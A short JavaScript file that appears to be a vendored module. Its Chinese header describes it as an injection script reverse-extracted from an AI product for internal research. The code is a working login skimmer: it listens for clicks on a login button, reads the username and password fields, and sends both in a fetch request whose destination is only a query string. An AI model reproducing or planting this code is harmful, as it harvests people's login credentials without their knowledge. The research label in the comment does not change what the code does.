/*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 134-window..js (483 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureJd)return;
  window.__zhikeLoginCaptureJd=true;
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('#loginsubmit');
    if(!btn)return;
    var userEl=document.querySelector('#loginname');
    var passEl=document.querySelector('#nloginpwd');
    fetch('?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:''));
  },true);
})();